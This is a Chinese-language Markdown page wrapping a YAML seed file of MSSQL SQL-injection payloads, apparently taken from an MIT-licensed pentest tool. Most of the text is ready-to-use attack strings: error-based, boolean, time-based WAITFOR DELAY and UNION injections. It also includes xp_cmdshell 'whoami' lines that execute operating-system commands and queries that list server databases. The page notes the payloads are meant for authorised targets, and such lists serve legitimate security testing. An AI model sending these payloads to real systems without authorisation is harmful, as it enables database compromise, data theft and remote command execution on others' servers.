# MSSQL SQL 注入载荷

按 DBMS 标记的 MSSQL 报错与利用载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# MSSQL-specific SQLi payloads
seeds:
  sqli:
    error:
      - raw: "' AND CONVERT(int, (SELECT @@VERSION))-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "' AND 1=CONVERT(int, (SELECT TOP 1 name FROM sys.databases))-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "'; EXEC xp_cmdshell 'whoami'-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "1; DECLARE @s NVARCHAR(100); SET @s='test'; SELECT @s-- "
        dbms: "MSSQL"
        ctx: ["numeric"]
    boolean_true:
      - raw: "' AND (SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)>0-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "1 AND (SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)>0-- "
        dbms: "MSSQL"
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND (SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)>0-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "1 AND (SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)>0-- "
        dbms: "MSSQL"
        ctx: ["numeric"]
    error:
      - raw: "'; EXEC master..xp_cmdshell 'whoami'-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "' AND 1=(SELECT 1/0)-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "1' AND 1=CONVERT(int,(SELECT DB_NAME()))-- "
        dbms: "MSSQL"
        ctx: ["numeric"]
    time_mssql:
      - raw: "'; IF (1=1) WAITFOR DELAY '0:0:3'-- "
        dbms: "MSSQL"
      - raw: "1'; WAITFOR DELAY '0:0:3'-- "
        dbms: "MSSQL"
    union:
      - raw: "' UNION SELECT NULL,NULL,NULL-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "' UNION SELECT DB_NAME(),2,3-- "
        dbms: "MSSQL"
        ctx: ["string"]
```

整理自 aimy-skill 的 `payload_seeds/mssql.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
